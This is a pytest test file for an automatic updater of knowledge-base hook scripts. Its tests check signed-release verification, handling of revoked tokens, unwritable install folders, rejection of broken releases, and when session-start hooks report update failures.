def test_a_kb_that_is_away_is_asked_again_in_an_hour(machine, shelf, monkeypatch):
    release(shelf, 8, monkeypatch)
    (machine.hooks / "state" / ".update").write_text("checked=1\nresult=failed\nbad=5\nwhy=so\n")
    config = (machine.home / ".claude" / "kb-flush.env").read_text()
    machine.settings("KB_REST_URL=http://127.0.0.1:9")
    state = machine.auto()
    assert {k: state[k] for k in ("result", "bad", "why")} == dict(
        result="failed", bad="5", why="so"
    )
    assert 3000 < int(state["checked"]) + 72_000 - time.time() < 3700
    (machine.home / ".claude" / "kb-flush.env").write_text(config)
    assert machine.auto()["result"] == "ok"


def test_tokens_that_the_kb_refuses_are_said(machine, shelf, monkeypatch):
    """Four are tried at most. With those four revoked no release came any more, the state said
    ok, and the sessions of a project whose token still worked heard nothing."""
    due = release(shelf, 8, monkeypatch)
    tokens = machine.home / ".claude" / "kb-tokens.env"
    good, dead = tokens.read_text(), []
    for name in ("one", "two", "three", "four"):
        token = principals.create_principal(f"{name}@desk", kind="token", role="contributor")[1]
        principals.revoke(f"{name}@desk")
        dead.append(f"KB_TOKEN_{name.upper()}={token}\n")
    tokens.write_text(dead[0] + good + "".join(dead[1:]))
    before = machine.files()

    state = machine.auto()
    assert state["result"] == "failed" and state["bad"] == "", "nothing is wrong with the release"
    assert machine.auto(again=False) == state, "asked once a day, not at every start"
    said = _start(machine)
    refused = "KB_TOKEN_FOUR, KB_TOKEN_THREE, KB_TOKEN_TWO, KB_TOKEN_ONE"
    assert f"the KB refused every credential tried here: {refused}. Nothing changed." in said
    assert 'kb_setup(project="...")' in said and "kbg_" not in said
    assert machine.files() == before
    by_hand = machine.update()
    assert by_hand.returncode == 1 and f"tried here: {refused}. Nothing" in by_hand.stderr

    tokens.write_text(good)
    assert machine.auto()["result"] == "ok" and machine.stamp() == due.version


@pytest.mark.skipif(os.geteuid() == 0, reason="root can write everywhere")
def test_a_folder_that_cannot_be_written_is_said(machine, shelf, monkeypatch):
    """It belongs to root after an installation with sudo, say. No lock can be made there, which
    looked like another update: nothing ever came, and by hand the reason was a wrong one."""
    due = release(shelf, 8, monkeypatch)
    before = machine.files()
    machine.setup.chmod(0o555)
    try:
        state = machine.auto()
        assert state["result"] == "failed" and state["bad"] == ""
        assert "~/.claude/kb-setup cannot be written" in _start(machine)
        by_hand = machine.update()
        assert by_hand.returncode == 1 and "kb-setup cannot be written" in by_hand.stderr
        assert "another update" not in by_hand.stderr
    finally:
        machine.setup.chmod(0o755)
    assert machine.files() == before
    assert machine.auto()["result"] == "ok" and machine.stamp() == due.version
    left = {p.name for p in machine.setup.iterdir()} - set(due.files)
    assert left == {"update.log"}


@pytest.mark.parametrize("program", ["ssh-keygen", "sha256sum", "always accepts"])
def test_a_machine_that_cannot_check_signatures(
    url, shelf, machine, monkeypatch, tmp_path, program
):
    """An ssh-keygen that is too old, or nothing to compute a digest with: updated by hand, as
    before. A signed list says nothing about files that nobody can compare with it."""
    release(shelf, 8, monkeypatch)
    for box in (machine, Machine(tmp_path / "old", url)):
        if program == "always accepts":
            box.program("ssh-keygen", f'#!/bin/sh\n{shutil.which("ssh-keygen")} "$@"\nexit 0\n')
        else:
            box.program(program, "#!/bin/sh\necho 'unknown option' >&2\nexit 1\n")
    before = machine.files()
    state = machine.auto()
    assert state["result"] == "no-signer" and "can no longer check signatures" in state["why"]
    assert machine.files() == before

    done = box.update()
    assert done.returncode == 0, done.stderr
    assert "updates:  by hand" in done.stdout and "OpenSSH 8.1" in done.stdout
    assert not box.pin.exists() and box.stamp() == setup_manifest.version()


def test_the_installer_keeps_the_key_it_knows(machine, shelf, monkeypatch):
    release(shelf, 0, monkeypatch)
    pin = machine.pin / "allowed_signers"
    known = pin.read_text()
    other = known.replace(known.split()[-1], known.split()[-1][::-1])
    (hook_release._root() / "signer").write_text(other)
    done = machine.run(SKILL / "update.sh", "--trust")
    assert "REFUSED: this KB signs with another key" in done.stdout
    assert pin.read_text() == known


@pytest.mark.parametrize("served", ["", "<html>sign in</html>\n", "kb-hooks ssh-ed25519 AAAA\n"])
def test_only_a_key_is_learned(url, shelf, tmp_path, served):
    if served:
        hook_release._root().mkdir()
        (hook_release._root() / "signer").write_text(served)
    box = Machine(tmp_path / "new", url)
    done = box.update()
    assert done.returncode == 0 and not (box.pin / "allowed_signers").exists()
    why = "did not say which key" if served else "this KB signs no releases"
    assert re.search(rf"updates:  by hand .*{why}", done.stdout)


def test_the_real_self_test_on_the_way(machine, shelf, monkeypatch):
    shutil.copy(SKILL / "kb-selftest.sh", shelf)
    good = release(shelf, 8, monkeypatch)
    machine.auto()
    assert machine.stamp() == good.version
    release(shelf, 7.5, monkeypatch, flush_session_to_kb="if then")
    state = machine.auto()
    assert state["result"] == "failed" and "syntax error" in state["why"]
    assert machine.stamp() == good.version


def _start(machine: Machine, source: str = "startup", **env: str) -> str:
    event = '{"hook_event_name":"SessionStart","source":"%s","cwd":"%s","session_id":"s1"}'
    folder = machine.home / "acme"
    folder.mkdir(exist_ok=True)
    done = machine.run(
        machine.hooks / "kb-hook-dispatch.sh", "SessionStart", stdin=event % (source, folder), **env
    )
    assert done.returncode == 0
    return done.stdout


def test_a_session_start_updates_and_says_once_what_went_wrong(machine, shelf, monkeypatch):
    good = release(shelf, 8, monkeypatch)
    machine.look_again()
    said = _start(machine)
    assert "OUT OF DATE" not in said, "it takes care of that itself"
    deadline = time.monotonic() + 60
    while machine.stamp() != good.version and time.monotonic() < deadline:
        time.sleep(0.2)
    assert machine.stamp() == good.version

    state = machine.hooks / "state" / ".update"
    while "result=ok" not in state.read_text() or (machine.setup / ".update.lock").exists():
        assert time.monotonic() < deadline
        time.sleep(0.2)
    state.write_text(f"checked={int(time.time())}\nresult=failed\nbad=1\nwhy=It broke.\n")
    assert "It broke" not in _start(machine, CLAUDE_CODE_ENTRYPOINT="sdk-cli")
    assert not state.with_name(".update.told").exists()
    attended = _start(machine, "resume", CLAUDE_CODE_ENTRYPOINT="cli")
    assert "[KB setup] Tell your user: It broke. Details: " in attended
    assert "It broke" not in _start(machine, CLAUDE_CODE_ENTRYPOINT="cli")

    state.write_text(f"checked={int(time.time())}\nresult=ok\nbad=\nwhy=\n")
    assert "It broke" not in _start(machine)
    state.write_text(f"checked={int(time.time())}\nresult=failed\nbad=1\nwhy=It broke.\n")
    assert "It broke" not in _start(machine, CLAUDE_CODE_SESSION_ATTENDED="0")
    assert "It broke" in _start(
        machine, CLAUDE_CODE_ENTRYPOINT="sdk-cli", CLAUDE_CODE_SESSION_ATTENDED="1"
    )

    machine.settings("KB_HOOK_AUTO_UPDATE=0\r")  # added on Windows
    release(shelf, 7.5, monkeypatch)
    assert "Your hook scripts are OUT OF DATE" in _start(machine)
